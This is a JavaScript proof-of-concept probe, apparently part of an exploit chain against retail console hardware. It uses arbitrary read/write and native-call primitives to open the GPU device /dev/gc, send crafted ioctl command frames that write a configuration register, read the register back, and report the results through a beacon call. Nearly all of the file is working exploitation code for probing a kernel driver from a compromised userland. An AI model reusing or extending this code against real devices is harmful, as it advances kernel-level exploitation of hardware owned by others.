// probe298 — validate SET_CONFIG_REG by writing the oracle register 0x226e
// (offset 0x26e) and reading it back through the existing 0x40108129 oracle.
// Same proven structure as probe294 (which ran all 3 rounds on retail).
// R0: open("/dev/gc")
// R1: frame SET_CONFIG_REG 0x226e = 0x12345678, then frame-close
// R2: 0x40108129 oracle read -> if 0x226e is 0x12345678, SET works
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, CLOSE = 0xc0088133, FRAME = 0xc0488131;
let P = 0, FS = 0, C = 0, ro = 0, fd = -1, setr = -2, closer = -2, readr = -2, r226e = 0, e = -9;
function base(F) {
  for (let i = 0; i < 72; i++) write8(F + i, 0);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0); write32(F + 0x1c, 0); write32(F + 0, 0); write32(F + 0x44, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  FS = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  base(FS);
  write32(FS + 0x04, 0xc0016800); // SET_CONFIG_REG
  write32(FS + 0x08, 0x0000026e); // 0x226e - 0x2000
  write32(FS + 0x0c, 0x12345678); // marker value
  write32(FS + 0x10, 0xc0031000); // NOP count3 absorbs forced idx10
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, FS], tag: 'set' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { setr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1])); closer = v[2] === null ? -2 : Number(BigInt.asIntN(64, v[2])); }
  else {
    readr = v[1] === null ? -2 : Number(BigInt.asIntN(64, v[1]));
    r226e = Number((u64(ro) >> 8n) & 0xffffffffn);
  }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, v[v.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return R + 1 >= 3;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P298', `fd=${fd}|set=${setr}|close=${closer}|read=${readr}|r226e=${h(r226e)}|e${e}`);
}
